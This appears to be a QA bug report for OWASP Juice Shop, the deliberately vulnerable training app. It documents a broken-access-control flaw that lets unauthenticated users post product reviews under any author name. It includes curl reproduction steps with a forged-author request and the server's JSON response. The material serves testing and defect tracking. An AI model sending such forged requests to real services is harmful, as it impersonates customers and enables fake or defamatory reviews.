# JS-011 Guests can post reviews under any author name

| Field       | Value                                                                                                                      |
| ----------- | -------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S2 Major                                                                                                                   |
| Priority    | P2                                                                                                                         |
| Status      | Known (by design)                                                                                                          |
| Story       | US-09                                                                                                                      |
| OWASP       | A01:2025 Broken Access Control · API1:2023 Broken Object Level Authorization                                               |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b` |
| Tracked by  | `targets/juice-shop/tests/api/products.spec.ts` (`DEFECTS.guestReview`)                                                    |

## Preconditions

None. No account or token is needed.

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
# No Authorization header; the author is someone else.
curl -s -w '\nHTTP %{http_code}\n' -X PUT "$BASE/rest/products/1/reviews" -H 'Content-Type: application/json' \
  -d "{\"message\":\"Forged review ($PREFIX)\",\"author\":\"someone-else@shopguard.test\"}"
curl -s "$BASE/rest/products/1/reviews" | grep -o "{[^{}]*Forged review ($PREFIX)[^{}]*}"
```

## Expected

HTTP 401 for a guest. For a signed-in customer the server sets the author from the session and ignores any author in
the body.

## Actual

HTTP 201. The review is published on product 1 under the author name sent in the body.

## Evidence

```text
{"status":"success"}
HTTP 201
{"product":"1","message":"Forged review (forkc-3)","author":"someone-else@shopguard.test","likesCount":0,"likedBy":[],"_id":"52qy9et6YQSv2acEP","liked":true}
```

## Impact

Anyone can publish reviews in a real customer's name, for fake praise or defamation. Reviews cannot be deleted
through the public API, so forged ones stay until an operator intervenes (locally: `npm run env:reset`).
